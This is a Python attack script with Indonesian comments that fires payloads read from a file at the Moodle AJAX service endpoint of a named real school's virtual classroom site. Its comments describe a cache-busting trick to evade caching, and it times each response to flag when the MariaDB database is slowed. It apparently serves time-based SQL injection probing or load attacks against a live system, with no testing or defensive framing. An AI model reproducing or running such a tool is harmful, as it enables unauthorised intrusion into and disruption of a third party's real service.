import requests
import json
import time
import random
import sys

TARGET_URL = "https://virtualclass.smpm12gkb.sch.id/lib/ajax/service.php"
PAYLOAD_FILE = "peluru_asli_ngawi_selatan.txt"

HEADERS = {
    "Content-Type": "application/json",
    "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36",
    "X-Requested-With": "XMLHttpRequest"
}

def fire_payloads():
    try:
        with open(PAYLOAD_FILE, "r") as f:
            payloads = f.readlines()
    except FileNotFoundError:
        print(f" Error: {PAYLOAD_FILE} gak ketemu!")
        return

    print(f"🚀 [TUATHA DÉ - the argo sniper from ngawi] Target: {TARGET_URL}\n")

    for i, line in enumerate(payloads):
        line = line.strip()
        if not line: continue

        # --- TEKNIK CACHE BUSTER ---
        # Kita tambahin parameter 'cache_buster' dengan angka random 1-999999
        try:
            data = json.loads(line)
            for item in data:
                if "args" in item:
                    item["args"]["cache_buster"] = random.randint(1, 999999)
            
            # String JSON tetep sama strukturnya, tapi isinya beda dikit tiap detik
            final_payload = json.dumps(data)
        except:
            final_payload = line # Fallback kalo formatnya bukan JSON list

        print(f"🔥 Sending Peluru #{i+1} (Unique ID: {random.randint(100,999)})...")
        
        start_time = time.time()
        try:
            response = requests.post(TARGET_URL, data=final_payload, headers=HEADERS, timeout=20)
            duration = time.time() - start_time

            print(f"   [+] Status : {response.status_code}")
            print(f"   [+] Time   : {duration:.2f}s")
            
            if duration > 3:
                print(f"   [©] ANALYSIS: CACHE! MariaDB 11.8.3 dipaksa mikir {duration:.2f} detik!")
            
            # Cek respon
            try:
                res_json = response.json()
                error_msg = res_json[0].get('errorcode') if isinstance(res_json, list) else res_json.get('errorcode')
                print(f"   [💬] Server Respon: {error_msg if error_msg else 'None (Success)'}")
            except:
                print(f"   [?] Raw: {response.text[:50]}...")

        except Exception as e:
            print(f"   [💀] TIMEOUT/ERROR: Server mungkin megap-megap! ({e})")
        
        print("-" * 60)
        time.sleep(1) # Jeda dikit biar gak kaget servernya

if __name__ == "__main__":
    fire_payloads()
